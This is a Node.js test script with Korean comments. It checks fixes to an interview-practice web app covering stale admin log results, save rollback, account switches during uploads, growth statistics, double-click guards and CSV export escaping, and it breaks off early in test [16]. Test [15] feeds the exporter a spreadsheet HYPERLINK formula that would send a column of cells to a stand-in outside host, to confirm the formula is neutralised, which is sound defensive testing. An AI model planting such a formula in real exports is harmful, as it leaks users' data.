// 실행: node scripts/tests/test_review_fixes_1209.js index.html   (Node가 없으면 Cursor·VS Code 실행 파일을 ELECTRON_RUN_AS_NODE=1로)
// 2026-12-09 남겨 둔 작은 문제 3가지 (사용자 "1~3번 모두 진행해줘")
//  [1] 관리자 › AI 사용 기록·지시문 감지 기록: 필터를 빨리 바꾸면 늦게 온 앞 결과가 지금 목록을 덮던 것 → 마지막에 부른 것만 씀 (AiLogAdmin.load·loadGuard)
//  [2] 관리자 › 음성 용어 '선택한 것 한꺼번에 넣기': 저장에 실패하면 버튼이 '넣는 중…'으로 멈추고 고른 것도 풀리던 것 → 되돌림 (SttAdmin.acceptSel)
//  [3] 서류(자기소개서·이력서)를 읽는 사이 다른 계정으로 바뀌면 앞 사람 서류가 새 계정에 저장되던 것 → 넣지 않음 (DocBox.upload 등 4곳)
//  [4]~[14] 스스로 훑어본 점검 (docs/sweep-2026-12-09.md 2·3절)
//  [15]~[18] 두 번째 훑어보기 (같은 문서 6절): 엑셀 수식 글자, 오류 안내(기능 없음·로그인 끊김·서버 함수), 대화 기록 복사 거절, 화면 높이 dvh 대비
//  [26]~[35] 네 번째 훑어보기 A~K (같은 문서 10절, 사용자 "a~k 다고쳐"): 요청 시간 제한·로그인 끊긴 창 저장·두 창·다른 계정·복습 뒤 설정·지난 기록·이어하기 설정·날짜 바뀜·연습 준비 합치기
//  [36]~[44] 다섯째 훑어보기 (같은 문서 11절): 저장 공간 가득·막힘, 글자 단위 자르기, 늦게 온 결과, 두 번 눌림, 켜진 채 남는 카메라·마이크, 공용 PC 학교 자료
//  [50]~[55] 여섯째 훑어보기 (같은 문서 12절): 실력 변화 예전 5점·못 읽음 기억, 교직원 오류 우리말, 메뉴 없이 로그아웃할 때 도구 창, 토론·학생 화면 Esc, 요청 창, 영상 뒤로, 캡처 미리보기
//  [45]~[49] 11-2절 L~P (사용자 "l~~p 다 고쳐"): 몰입형 내 화면 보기, 카메라 켜기 겹침, 기록 저장 깨진 글자, 입장 두 번, 면접 준비 한글 Enter
//  [56]~[58] 12-2절 Q~S (사용자 "q~S 다고쳐"): 결과 화면 다듬기 AI 두 번, 첫 로그인 안내 Enter, 끊긴 면접관 문장 메모리
//  [59]~[63] 일곱째 훑어보기 (같은 문서 13절): 이용 보고서 토론 절·한마디 다시 읽기·인쇄, 공용 PC 조건·답변 노트, 엑셀 시간, 관리자 서버 함수 시간 제한
//  [64]~[68] 13-2절 T~Z (사용자 "다고쳐"), [69]~[71] 여덟째 훑어보기 (같은 문서 14절)
//  [79]~[81] 열째 훑어보기 (같은 문서 16절): 입력 값·긴 글과 빈 값·저장 뒤 남는 예전 값, [82] 16-2 a~c (사용자 "a~c 다고 쳐줘")
//  [83] 12-10 그대로 둔 것 다시 보기 (같은 문서 18절): 이용 보고서 점수 분포 % 합 100, [84] 결과 화면 다시 연습하기 난이도 (사용자 "고쳐줘")
//  [72]~[78] 아홉째 훑어보기 (같은 문서 15절, 사용자 "다고쳐"): 관리자 4가지, 면접 8가지(목소리 시간 제한·인터넷 끊김·멈췄다 이어 듣기·화면 잠김 등), 한글 입력 칸 3가지
const vm = require('vm');
const { readApp, finders, checker } = require('./lib/app');
const APP = readApp(process.argv[2] || 'index.html'); const L = APP.split('\n');
const { obj, fnSrc } = finders(L);
const { ok, done } = checker();
const tick = () => new Promise(r => setImmediate(r));
const ticks = async (n = 8) => { for (let i = 0; i < n; i++) await tick(); };
const deferred = () => { let res, rej; const p = new Promise((a, b) => { res = a; rej = b; }); return { p, res, rej }; };
/** 무엇을 불러도 자기를 돌려주고, 기다리면 val을 주는 가짜 질의 */
const chain = (p) => { const q = { then: (a, b) => p.then(a, b) }; for (const k of ['select', 'eq', 'neq', 'gte', 'in', 'order', 'range', 'maybeSingle', 'ilike', 'or']) q[k] = () => q; return q; };
const el = () => ({ style: {}, classList: { add() {}, remove() {} }, textContent: '', value: '', className: '', innerHTML: '' });

(async () => {
  console.log('[1] AI 사용 기록·지시문 감지 기록: 마지막에 부른 것만 목록에 씀');
  { const mk = () => { const pend = [];
      const sb = { from: () => chain(Promise.resolve({ data: null, count: 0 })), rpc: () => Promise.resolve({ data: [] }) };
      const c = vm.createContext({ console: { warn() {} }, Date, Number, Math, Object, Promise, Array, state: { adminUsers: [] }, sb, document: { getElementById: () => null } });
      vm.runInContext(obj('AiLogAdmin') + '\nthis.A = AiLogAdmin;', c);
      const A = c.A; A.render = () => { A._r = (A._r || 0) + 1; };
      A.query = () => { const d = deferred(); pend.push(d); return chain(d.p); };
      A.gQuery = () => { const d = deferred(); pend.push(d); return chain(d.p); };
      return { A, pend }; };
    { const { A, pend } = mk();
      A.load(true); A.f.fn = 'grade-answer'; A.load(true); await ticks();
      pend[1].res({ data: [{ id: 'B' }] }); await ticks(); ok(A.rows.map(r => r.id).join() === 'B' && !A.loading, '나중에 부른 결과가 먼저 오면 그것을 씀');
      pend[0].res({ data: [{ id: 'A' }] }); await ticks(); ok(A.rows.map(r => r.id).join() === 'B' && !A.loading, '늦게 온 앞 결과는 버림 (예전엔 A로 덮임)');
    }
    { const { A, pend } = mk();
      A.load(true); A.load(true); await ticks();
      pend[1].res({ data: [{ id: 'B' }] }); await ticks(); pend[0].res({ error: { message: '느린 실패' } }); await ticks();
      ok(A.err === '' && A.rows[0].id === 'B', '늦게 온 앞 실패도 지금 목록에 오류를 띄우지 않음');
    }
    { const { A, pend } = mk();
      A.load(true); await ticks(); pend[0].res({ error: { message: '권한 없음' } }); await ticks();
      ok(A.err === '권한 없음' && !A.loading, '한 번만 부르고 실패하면 예전처럼 오류를 보여 줌');
    }
    { const { A, pend } = mk(); A.tab = 'guard';
      A.load(true); A.G.f.level = 'high'; A.load(true); await ticks();
      pend[1].res({ data: [{ id: 'g2' }] }); await ticks(); pend[0].res({ data: [{ id: 'g1' }] }); await ticks();
      ok(A.G.rows.map(r => r.id).join() === 'g2' && !A.G.loading, '지시문 감지 기록도 늦게 온 앞 결과는 버림');
      A.loadGuard(false); await ticks(); pend[2].res({ data: [{ id: 'g3' }] }); await ticks();
      ok(A.G.rows[0].id === 'g3', '다음 쪽 넘기기는 예전처럼 바뀜');
    }
  }

  console.log("[2] 음성 용어 '한꺼번에 넣기': 저장 실패면 고른 것·버튼을 되돌림");
  { const mk = (saveOk) => { const els = { 'sf-bulk-add': { disabled: false, textContent: '' }, 'sf-bulk-skip': { disabled: false }, 'sf-all': { checked: false }, 'sf-sel-n': { textContent: '' }, 'sf-also-past': { checked: false }, 'sf-cand-0': { value: '바른말' }, 'sf-cand-1': { value: '둘째' } };
      const toasts = [];
      const c = vm.createContext({ console, Date, Set, document: { getElementById: id => els[id] || null }, showToast: m => toasts.push(m), SttDict: { ok: () => '', pairs: [] } });
      vm.runInContext(`this.S = { cands: [{ wrong: '틀린말', right: '바른말' }, { wrong: '첫째', right: '둘째' }], sel: new Set(['틀린말', '첫째']),\n${fnSrc('  syncSel(){')}\n${fnSrc('  async acceptSel(){')} };`, c);
      const S = c.S; S.save = async (pairs) => { S._saved = pairs; if (saveOk) S.sel = new Set(); return saveOk; }; S.applyPast = async () => 0;
      return { S, els, toasts }; };
    { const { S, els, toasts } = mk(false);
      await S.acceptSel();
      ok(S.sel.size === 2 && S.sel.has('틀린말') && S.sel.has('첫째'), '저장 실패 → 고른 것 그대로 (예전엔 빈 것)');
      ok(els['sf-bulk-add'].disabled === false && els['sf-bulk-add'].textContent === '선택한 2개 한꺼번에 넣기', "버튼이 '넣는 중…'에 멈추지 않고 다시 누를 수 있음");
      ok(els['sf-sel-n'].textContent === '2개 고름' && toasts.length === 0, '고른 수 표시도 되돌림 · 성공 알림 없음 (실패 알림은 save가 띄움)');
      ok(S._saved.length === 2, '저장하려던 것은 고른 두 개');
    }
    { const { S, toasts } = mk(true);
      await S.acceptSel();
      ok(S.sel.size === 0 && toasts.length === 1 && /2개를 목록에 넣었어요/.test(toasts[0]), '성공하면 예전처럼 비우고 알림');
    }
  }

  console.log('[3] 서류를 읽는 사이 다른 계정으로 바뀌면 새 계정에 저장하지 않음');
  { const mk = () => { const els = {}, saved = [], ex = [];
      const st = { currentUser: { id: 'stuA' }, customQuestions: [], resumeFull: '', cvFull: '' };
      const c = vm.createContext({ console: { warn() {} }, Date, state: st, setTimeout: () => 0,
        document: { getElementById: id => els[id] || (els[id] = el()) },
        DocText: { ok: () => true, kind: () => 'pdf', LABEL: 'PDF', extract: () => { const d = deferred(); ex.push(d); return d.p; } },
        DocQ: { clean: s => s, fromCv: () => [] }, AiSwitch: { on: () => false },
        saveResumeText: async (n, t) => { saved.push(['resume', st.currentUser && st.currentUser.id, t]); return true; },
        saveCvText: async (n, t) => { saved.push(['cv', st.currentUser && st.currentUser.id, t]); return true; },
        refreshDocQuestions() {}, syncResumeCard() {}, syncCvCard() {}, renderMyPageResume: async () => {}, renderMyPageCv: async () => {}, PrepRoom: {}, Activity: { log() {} } });
      vm.runInContext([fnSrc('async function processResumeFileInner(file){'), fnSrc('async function handleMyPageResumeUpload(event){'), fnSrc('async function readCvPdf(file, statusEl){'), fnSrc('async function processCvFile(file){'), fnSrc('async function handleMyPageCvUpload(event){')].join('\n')
        + `\nthis.F = { processResumeFileInner, handleMyPageResumeUpload, processCvFile, handleMyPageCvUpload };\nthis.D = { busy:'', msg:null, mount(){ this._m = (this._m || 0) + 1; }, say(){}, count(){ return 1; },\n${fnSrc('  async upload(k, file){')} };`, c);
      return { c, st, saved, ex }; };
    const file = { name: 'a.pdf', size: 10 }, ev = () => ({ target: { files: [file], value: 'x' } });
    const runs = [
      ['면접 준비 흐름 서류 칸 (자기소개서)', (c) => c.D.upload('resume', file)],
      ['면접 준비 흐름 서류 칸 (이력서)', (c) => c.D.upload('cv', file)],
      ['홈 자기소개서 올리기', (c) => c.F.processResumeFileInner(file)],
      ['마이페이지 자기소개서', (c) => c.F.handleMyPageResumeUpload(ev())],
      ['홈 이력서 올리기', (c) => c.F.processCvFile(file)],
      ['마이페이지 이력서', (c) => c.F.handleMyPageCvUpload(ev())],
    ];
    for (const [name, go] of runs) {
      { const { c, st, saved, ex } = mk();
        const p = go(c); await ticks(); st.currentUser = { id: 'stuB' }; ex[0].res('학생A 자기소개서 글'); await p; await ticks();
        ok(saved.length === 0 && !st.resumeFull && !st.cvFull, `${name}: 바뀐 계정에 저장하지 않고 화면에도 넣지 않음`);
        if (name.startsWith('면접 준비')) ok(c.D.busy === '' , `${name}: '읽는 중'에 멈추지 않음`);
      }
      { const { c, st, saved, ex } = mk();
        const p = go(c); await ticks(); ex[0].res('내 서류 글'); await p; await ticks();
        ok(saved.length === 1 && saved[0][1] === 'stuA' && saved[0][2] === '내 서류 글', `${name}: 같은 계정이면 예전처럼 저장`);
      }
    }
    { const { c, st, saved, ex } = mk(); st.currentUser = null;
      const p = c.F.processResumeFileInner(file); await ticks(); ex[0].res('글'); await p; await ticks();
      ok(saved.length === 1 && st.resumeFull === '글', '로그인 전 그대로면 예전과 같음 (저장 함수가 알아서 거름)');
    }
    { const { c, st, saved, ex } = mk();
      const p = c.D.upload('resume', file); await ticks(); st.currentUser = null; ex[0].res('글'); await p; await ticks();
      ok(saved.length === 0 && !st.resumeFull, '읽는 사이 로그아웃해도 넣지 않음');
    }
  }
  console.log('[4] 학생 성장 화면 항목별 변화: 처음·최근이 겹치지 않게 (2~5회에서 +0만 보이던 것)');
  { const run = async (scores) => { const els = {};
      const recs = scores.map((s, i) => ({ id: 'r' + i, timestamp: Date.now() - (scores.length - i) * 3600000, score: 70, fieldId: 'f', dateShort: '12.0' + i }));
      const c = vm.createContext({ Date, Math, Number, String, Object, Array, JSON, state: { historyRecords: recs, growthDays: 0 }, FIELDS: [],
        document: { getElementById: id => els[id] || (els[id] = { textContent: '', innerHTML: '' }) },
        practiceStreak: () => ({ streak: 0, doneToday: false }), gwLineSvg: () => '', renderActivityCalendar() {}, escapeHtml: s => String(s),
        GW_AXES: ['내용', '구조'], GW_SHORT: {}, Rubric: { detectType: () => 'x' }, QTYPE_INFO: {},
        GrowthData: { axesFor: async (pool) => pool.map(r => ({ axes: { '내용': scores[+r.id.slice(1)], '구조': 60 }, answers: [] })) } });
      vm.runInContext(fnSrc('async function renderGrowthPage(){') + '\nthis.go = renderGrowthPage;', c);
      await c.go(); return { ax: els['gw-axes'].innerHTML, sc: els['gw-axes-scope'].textContent }; };
    let r = await run([50, 80]); ok(/\(\+30\)/.test(r.ax) && r.sc === '처음 → 최근', `2회: 처음 50 → 최근 80이면 +30 (예전엔 +0) · "${r.sc}"`);
    r = await run([50, 60, 80]); ok(/\(\+30\)/.test(r.ax), '3회: 첫 회와 마지막 회를 비교 (+30)');
    r = await run([50, 50, 80, 80]); ok(/\(\+30\)/.test(r.ax) && r.sc === '처음 2회 → 최근 2회', `4회: 앞 2회·뒤 2회 (+30, 예전엔 +10) · "${r.sc}"`);
    r = await run([40, 40, 40, 60, 90, 90, 90]); ok(/\(\+50\)/.test(r.ax) && r.sc === '처음 3회 → 최근 3회', '6회 넘으면 예전처럼 처음 3회 → 최근 3회');
    r = await run([70]); ok(!/\(\+/.test(r.ax) && r.sc === '이번 1회' && /새 항목/.test(r.ax), '1회는 예전처럼 비교 없이');
    ok(/\(\+0\)/.test((await run([60, 60])).ax), '정말 같으면 +0');
  }

  console.log("[5] 성장 화면 '지금 속도면 약 N회 뒤': 1회당 오름으로 셈");
  { const run = async (scores) => { const els = {};
      const recs = scores.map((s, i) => ({ id: 'r' + i, timestamp: Date.now() - (scores.length - i) * 3600000, score: s, fieldId: 'f', dateShort: '' }));
      const c = vm.createContext({ Date, Math, Number, String, Object, Array, state: { historyRecords: recs, growthDays: 0 }, FIELDS: [],
        document: { getElementById: id => els[id] || (els[id] = { textContent: '', innerHTML: '' }) },
        practiceStreak: () => ({ streak: 0 }), gwLineSvg: () => '', renderActivityCalendar() {}, escapeHtml: s => String(s), GW_AXES: [], GW_SHORT: {}, Rubric: { detectType: () => 'x' }, QTYPE_INFO: {},
        GrowthData: { axesFor: async (pool) => pool.map(() => ({ axes: {}, answers: [] })) } });
      vm.runInContext(fnSrc('async function renderGrowthPage(){') + '\nthis.go = renderGrowthPage;', c);
      await c.go(); const m = /지금 속도면 약 (\d+)회 뒤|꾸준히 하면 올라가요|목표를 넘었어요/.exec(els['gw-kpis'].innerHTML); return m && (m[1] ? +m[1] : m[0]); };
    // 20회: 앞 10회 평균 45, 뒤 10회 평균 55 → d 10, 1회에 1점씩 → 평균 50에서 75까지 25회 → 50회 안이라 '약 25회 뒤' (예전엔 '3회 뒤')
    ok(await run([...Array(10).fill(45), ...Array(10).fill(55)]) === 25, '20회·앞뒤 차 10점 → 약 25회 뒤 (예전엔 3회 뒤)');
    ok(await run([60, 60, 70, 70]) === 2, '4회·앞뒤 차 10점 → 1회에 5점 → 평균 65에서 75까지 약 2회 뒤 (예전엔 1회)');
    ok(await run([...Array(10).fill(60), ...Array(10).fill(61)]) === '꾸준히 하면 올라가요', '50회 넘게 걸리면 횟수 대신 "꾸준히 하면 올라가요"');
    ok(await run([80, 80, 90, 90]) === '목표를 넘었어요', '목표를 넘으면 예전 그대로');
  }

  console.log('[6] 연습 과제 엑셀 "마지막 연습"은 기기 날짜');
  { const rows = [];
    const c = vm.createContext({ Date, Math, String, Number, downloadCsv: (n, r) => rows.push(...r) });
    vm.runInContext(obj('TaskCalc') + `\nthis.T = TaskCalc; this.S = { whoTxt(){ return '전체'; }, prog(){ return this._p; },\n${fnSrc('  csv(t){')} };`, c);
    const kst = new Date(2026, 11, 9, 7, 30);   // 기기 날짜 12월 9일 아침 7시 30분 (한국이면 UTC로는 8일)
    c.S._p = { n: 1, done: [], rows: [{ p: { name: '가', dept: '경제학과' }, n: 1, last: { created_at: kst.toISOString() }, sc: [70] }] };
    c.S.csv({ title: '과제', need: 3, starts_on: '2026-12-01', due_on: '2026-12-31', kind: 'major' });
    const r = rows.find(x => x[0] === '가'); ok(r && r[4] === '2026-12-09', `마지막 연습 = 기기 날짜 2026-12-09 (받은 값 ${r && r[4]})`);
  }

  console.log("[7] 실전 면접 복기 저장·친구 초대 '링크 만들기': 빨리 두 번 눌러도 하나만");
  { const ins = [], d1 = deferred(), d2 = deferred(); let n = 0;
    const sb = { from: t => { const q = { insert: row => { ins.push([t, row]); return q; }, update: () => q, eq: () => q, select: () => q, single: () => (n++ === 0 ? d1.p : d2.p) }; return q; } };
    const c = vm.createContext({ console, Date, Object, Promise, sb, escapeHtml: s => String(s), state: { currentUser: { id: 'me', name: '나' } }, showToast() {}, friendlyErr: () => '', document: { getElementById: () => null, querySelectorAll: () => [{ value: '질문' }] }, PracticeKit: { uid: () => 'me', aiOn: async () => false } });
    vm.runInContext(obj('RealReview') + '\n' + obj('Study') + '\nthis.R = RealReview; this.S = Study;', c);
    c.R.read = () => ({ items: [{ q: '질문', a: '' }] }); c.R.load = async () => {}; c.R.view = () => {};
    const a = c.R.save(false), b = c.R.save(false); await ticks(); ok(ins.filter(x => x[0] === 'real_reviews').length === 1, '복기 노트: 두 번 눌러도 저장 1번 (예전엔 2번)');
    d1.res({ data: { id: 1 } }); await a; await b; await ticks();
    c.R.cur = null; const a2 = c.R.save(false); await ticks(); ok(ins.filter(x => x[0] === 'real_reviews').length === 2, '저장이 끝나면 다시 저장할 수 있음');
    d2.res({ error: { message: 'x' } }); await a2; ok(c.R._sv === false, '실패해도 막힘이 풀림');
    const ins2 = [], dd = deferred();
    c.sb.from = t => { const q = { insert: row => { ins2.push(row); return q; }, select: () => q, single: () => dd.p }; return q; };
    c.S.load = async () => {}; c.S.link = () => 'u'; c.S.body = () => {}; c.S.foot = () => {};
    c.document.querySelectorAll = () => [{ value: '질문1' }];
    const s1 = c.S.create(), s2 = c.S.create(); await ticks(); ok(ins2.length === 1, '초대 링크: 두 번 눌러도 1개 (예전엔 2개)');
    dd.res({ data: { id: 'x', token: 't' } }); await s1; await s2; ok(c.S._mk === false, '만든 뒤 다시 누를 수 있음');
  }
  console.log("[8] 몰입형 면접 시작 직후 '면접 마치기': 몰입형 화면도 닫고 질문을 시작하지 않음");
  { const els = {}; const log = [];
    const c = vm.createContext({ console, Date, setTimeout: () => 0, clearInterval() {}, pauseTimerIv: null,
      state: { interviewMode: 'dialog', startTime: 5 }, document: { getElementById: id => els[id] || (els[id] = { textContent: '', classList: { add() {}, remove() {} } }) },
      stopRecognition() {}, updateListeningUI() {}, stopWaveAnim() {}, dialogPhase() {}, endInterview: () => log.push('end'),
      StenoVoice: { stop() {} }, showToast() {}, Activity: { log() {} }, stopCamera() {}, goDashboard: () => log.push('home'),
      StenoLoop: { running: false, pause() {} }, Imv: { active: true, end() { this.active = false; log.push('imv-end'); } } });
    vm.runInContext(fnSrc('function openConfirmEnd(){') + '\nthis.open = openConfirmEnd;', c);
    c.open(); els['btn-confirm-end'].onclick();
    ok(log.join(' ') === 'imv-end home' && !c.Imv.active, `준비 중(루프 시작 전) 마치기 → 몰입형 닫고 홈 (12-09 U부터 저장 안 함) (${log.join(' ')})`);
    log.length = 0; c.Imv.active = false; c.state.dialogRunFor = 5; c.open(); els['btn-confirm-end'].onclick(); ok(log.join(' ') === 'end', '질문을 시작한 면접은 예전 그대로');
    const rd = fnSrc('async function runDialogInterview(){'), g = rd.indexOf("if((state.endingFor && state.endingFor === (state.startTime || 0)) || (state.dialogAbortFor && state.dialogAbortFor === state.startTime))"), fq = rd.indexOf('FirstQWait.start();   // 2026-10-26c'), run = rd.indexOf('await StenoLoop.run(');
    ok(g > 0 && g < fq && fq < run && rd.slice(g, fq).includes('return;'), '질문 시작(StenoLoop.run) 바로 앞에서 이미 마친 면접이면 멈춤 — 준비 중 기다림(최대 몇 초)이 모두 그 앞');
    ok(rd.slice(0, g).split('await ').length - 1 >= 3, '기다리는 곳(인바디·질문은행·기관 자료)이 모두 확인 앞에 있음');
  }

  console.log('[9] 몰입형 녹화 상자: 그 면접의 녹화가 아니면 결과 화면에서도 지움 · 떠나면 영상 멈춤 · 계정 바뀌면 비움');
  { const box = { removed: 0, remove() { this.removed++; } }, vids = [{ paused: false, pause() { this.paused = true; } }];
    const c = vm.createContext({ state: { startTime: 100 }, window: { showScreen: () => 'r' }, Imv: { rec: null, review() {} },
      setTimeout: () => { c._rv = (c._rv || 0) + 1; return 0; }, document: { getElementById: id => id === 'imv-review' ? box : null, querySelectorAll: () => vids } });
    const i0 = L.findIndex(l => l.includes('const ss = window.showScreen;'));
    vm.runInContext(L.slice(i0, i0 + 3).join(String.fromCharCode(10)), c);
    c.Imv.rec = { startTime: 100, url: 'blob:a' };
    c.window.showScreen('screen-result'); ok(box.removed === 0 && c._rv === 1, '그 면접의 결과 화면: 녹화 상자를 그대로 두고 그림');
    c.window.showScreen('screen-dashboard'); ok(box.removed === 0 && vids[0].paused, '홈으로 가면 상자는 두되(돌아오면 보임) 틀던 영상을 멈춤');
    c.state.startTime = 200; c.window.showScreen('screen-result'); ok(box.removed === 1 && c._rv === 1, '다른 기록(지난 기록 열기)의 결과 화면: 앞 녹화 상자를 지움 (예전엔 남음)');
    const us = fnSrc('function userScopeReset(nextUid){'); let revoked = '';
    const c2 = vm.createContext({ URL: { revokeObjectURL: u => { revoked = u; } }, state: {}, Imv: { rec: { url: 'blob:x' } }, document: { getElementById: id => id === 'imv-review' ? box : null }, PrepSync: {}, StartFlow: {}, Inbody: {}, DocBox: {}, clearTimeout() {} });
    vm.runInContext(us + '\nthis.reset = userScopeReset;', c2); c2.reset(null);
    ok(c2.Imv.rec === null && revoked === 'blob:x' && box.removed === 2, '계정이 바뀌면 앞 사람 녹화를 비우고 상자도 지움');
  }

  console.log('[10] 결과 화면 등급 = 화면 종합 점수로 (기기 안 채점)');
  { const src = fnSrc('function renderResultReport(){');
    ok(/const sum = Rubric\.summarize\(rbs\);\n\s*if\(sum\.count\) sum\.grade = Rubric\.grade\(state\.lastAverageScore \|\| 0\);/.test(src), '요약을 만든 바로 다음 등급을 종합 점수로 바꿈 (요약 문장·등급 칸이 같이 씀)');
    const c = vm.createContext({}); vm.runInContext(`this.R = { ${fnSrc('  grade(t){')} };`, c);
    ok(c.R.grade(69) === 'B' && c.R.grade(72) === 'B+', '69점은 B (예전 화면: 답한 문항 평균 72로 B+), 다시 열 때도 B');
  }

  console.log('[11] 계정이 바뀌면(강제 로그아웃 포함) 장치 점검 카메라·마이크를 끔');
  { const run = (active, emb) => { const log = [];
      const c = vm.createContext({ URL: {}, state: { flEmbed: emb }, Imv: {}, clearTimeout: () => log.push('t'), closeSetup: () => log.push('close'), PrepSync: {}, StartFlow: {}, Inbody: {}, DocBox: {},
        document: { getElementById: id => id === 'modal-setup' ? { classList: { contains: () => active } } : (id === 'modal-flow' ? { classList: { remove() {} } } : null) } });
      vm.runInContext(fnSrc('function userScopeReset(nextUid){') + '\nthis.reset = userScopeReset;', c); c.reset(null); return log; };
    ok(run(true, false).includes('close'), '장치 점검 창이 열려 있으면 닫음 (카메라·마이크 막대 끔)');
    ok(run(false, true).includes('close'), '준비 화면 3단계(빌려 쓴 칸)여도 닫음');
    ok(!run(false, false).includes('close'), '열려 있지 않으면 건드리지 않음');
  }

  console.log('[12] 이용 보고서: 진행 중인 달·학기는 앞 기간의 같은 날 수까지와 비교');
  { const at = (y, m, d, h = 10) => new Date(y, m, d, h);
    const run = (now, key) => { const RD = Date; const c = vm.createContext({ Math, String, Number, Date: class extends RD { constructor(...a) { if (a.length) super(...a); else super(now.getTime()); } static now() { return now.getTime(); } } });
      vm.runInContext(`this.S = { rp:'m0', ${fnSrc('  rpPeriod(key){')} };`, c); return c.S.rpPeriod(key); };
    let P = run(at(2026, 11, 9), 'm0');
    ok(P.plabel === '11월 같은 기간' && P.prange === '2026.11.01 ~ 2026.11.09', `이번 달(12월 9일): 11월 1~9일과 비교 (${P.plabel} ${P.prange}, 예전엔 11월 전체)`);
    ok(P.pe.getTime() - P.ps.getTime() === at(2026, 11, 9).getTime() - P.s.getTime(), '비교 기간 길이 = 이번 달 지난 시간');
    P = run(at(2026, 11, 9), 'm1'); ok(P.plabel === '10월' && P.prange === '2026.10.01 ~ 2026.10.31', '지난달(끝난 달)은 예전처럼 그 앞 달 전체');
    P = run(at(2026, 2, 31, 12), 'm0'); ok(P.plabel === '2월' && P.prange === '2026.02.01 ~ 2026.02.28', '3월 31일처럼 앞 달보다 많이 지났으면 앞 달 전체(겹치지 않음)');
    P = run(at(2026, 11, 9), 'sem'); ok(P.plabel === '지난 학기 같은 기간' && P.prange.startsWith('2026.03.01 ~ 2026.06.'), `이번 학기(9월~): 지난 학기 같은 날 수까지 (${P.prange})`);
    P = run(at(2026, 11, 9), 'd30'); ok(P.plabel === '그 전 30일', '최근 30일·90일은 예전 그대로');
  }

  console.log('[13] 홈 완료 횟수: 50회 넘으면 전체 횟수로 · 홈 카드 "최근 30일"은 평균 칸에');
  { const src = fnSrc('async function renderDashboard(){');
    ok(/if\(history\.length >= 50 && state\.currentUser && scope && scope\.length\)/.test(src) && /count:'exact', head:true/.test(src) && /setTimeout\(\(\)=>r\(null\), 2000\)/.test(src), '50회일 때만 개수만 셈 (행은 안 읽음) · 2초 안에 못 세면 예전처럼');
    ok(/state\.historyTotal = null;/.test(src) && /\{ n: c\.count, of: history \}/.test(src), '이번에 읽은 기록 묶음에 붙여 둠 (다른 화면이 기록을 바꾸면 안 씀)');
    ok(/완료한 연습<\/p><div><span class="as-k">\$\{doneN\}/.test(src) && /평균 점수 · 최근 30일/.test(src) && /d3-stats-scope">전체 분야<\/span>/.test(src), "홈 카드: 완료 횟수는 전체 · '최근 30일'은 평균 칸");
    const ex = fnSrc('function renderHomeExtras(history, isAdmin, expired){'); ok(!/doneN/.test(ex) && /state\.historyTotal\.of === history/.test(ex), '아래 요약 칸도 같은 기준 (다른 함수라 doneN을 쓰지 않음)');
    // 성장 화면
    const run = async (n, totalN) => { const els = {}; const recs = Array.from({ length: n }, (_, i) => ({ id: 'r' + i, timestamp: 1000 + i, score: 60 + (i % 30), fieldId: 'f', dateShort: 'd' + i }));
      const st = { historyRecords: recs, growthDays: 0 }; if (totalN) st.historyTotal = { n: totalN, of: recs };
      const c = vm.createContext({ Date, Math, Number, String, Object, Array, state: st, FIELDS: [], document: { getElementById: id => els[id] || (els[id] = { textContent: '', innerHTML: '' }) },
        practiceStreak: () => ({ streak: 0 }), gwLineSvg: () => '', renderActivityCalendar() {}, escapeHtml: s => String(s), GW_AXES: [], GW_SHORT: {}, Rubric: { detectType: () => 'x' }, QTYPE_INFO: {}, GrowthData: { axesFor: async (p) => p.map(() => ({ axes: {}, answers: [] })) } });
      vm.runInContext(fnSrc('async function renderGrowthPage(){') + '\nthis.go = renderGrowthPage;', c); await c.go(); return els; };
    let e = await run(50, 120); ok(/<b>120<\/b><span>회<\/span>/.test(e['gw-kpis'].innerHTML) && e['gw-scope'].textContent === '전체 분야 · 최근 50회 (전체 120회)', `성장 화면: 완료 120회 · "${e['gw-scope'].textContent}"`);
    ok(/10회 완료<\/span><span class="d">달성/.test(e['gw-miles'].innerHTML) && !/10회 완료<\/span><span class="d">d9/.test(e['gw-miles'].innerHTML), '이정표: 실제 처음이 아닌 날짜 대신 "달성"');
    e = await run(12); ok(/<b>12<\/b>/.test(e['gw-kpis'].innerHTML) && /첫 연습 d0부터/.test(e['gw-scope'].textContent) && /10회 완료<\/span><span class="d">d9/.test(e['gw-miles'].innerHTML), '50회 안이면 예전 그대로 (첫 연습 날짜·10회째 날짜)');
  }

  console.log('[14] 예전 방식 면접: 인터넷 끊김 표시가 다음 질문으로 넘어가지 않음');
  { const src = fnSrc('function startRecognition(){'); ok(/if\(state\.sttWaitOnline && navigator\.onLine !== false\) state\.sttWaitOnline = false;/.test(src) && src.indexOf('sttWaitOnline = false') < src.indexOf('recognitionShouldRun = true'), '듣기를 시작할 때 인터넷이 연결돼 있으면 끊김 대기를 풂 (끊겨 있으면 그대로 기다림)'); }
  console.log('[15] 엑셀(CSV) 내보내기: = + - @로 시작하는 글을 수식으로 읽지 않게');
  { const c = vm.createContext({ String }); vm.runInContext(fnSrc('function csvCell(v){') + '\nthis.cell = csvCell;', c);
    ok(c.cell('=HYPERLINK("https://x.example/?"&C2:C300,"보기")') === `"'=HYPERLINK(""https://x.example/?""&C2:C300,""보기"")"`, '이름이 =HYPERLINK(…)면 앞에 \' 를 붙여 글로 (따옴표는 예전처럼 두 번)');
    ok(c.cell('- 분위기 편함\n- 1분 자기소개') === `"'- 분위기 편함\n- 1분 자기소개"`, "'- …'로 시작한 팁도 글로 (예전엔 #NAME?)");
    ok(c.cell('+82') === "'+82" && c.cell('@me') === "'@me" && c.cell('\tx') === "'\tx", '+ @ 탭도');
    ok(c.cell(-5) === '-5' && c.cell(0) === '0' && c.cell(72) === '72', '숫자(음수 포함)는 그대로 숫자');
    ok(c.cell('홍길동') === '홍길동' && c.cell('a,b') === '"a,b"' && c.cell(null) === '' && c.cell('x\ry') === '"x\ry"', '보통 글·쉼표·빈 값은 예전 그대로');
    ok(/const esc = csvCell;/.test(fnSrc('  exportCsv(){')) && APP.includes('M = this.d.sMap, esc = csvCell;'), '면접 후기·연습기록 엑셀도 같은 칸 만들기를 씀');
    ok(!APP.includes('return /[",\n]/.test(t)'), '맨 앞 글자를 안 보는 예전 CSV 칸 만들기(따로 만든 것)가 남아 있지 않음');
  }
  console.log('[16] 오류 안내: 기능이 아직 없음·로그인 끊김·서버 함수 실패를 알아듣게');
  { const mk = (admin, online) => { const c = vm.createContext({ String, navigator: { onLine: online !== false }, state: { currentUser: admin ? { isAdmin: true } : { isAdmin: false } } });
      vm.runInContext(fnSrc('function friendlyErr(e){') + '\nthis.f = friendlyErr;', c); return c.f; };
    const f = mk(false);
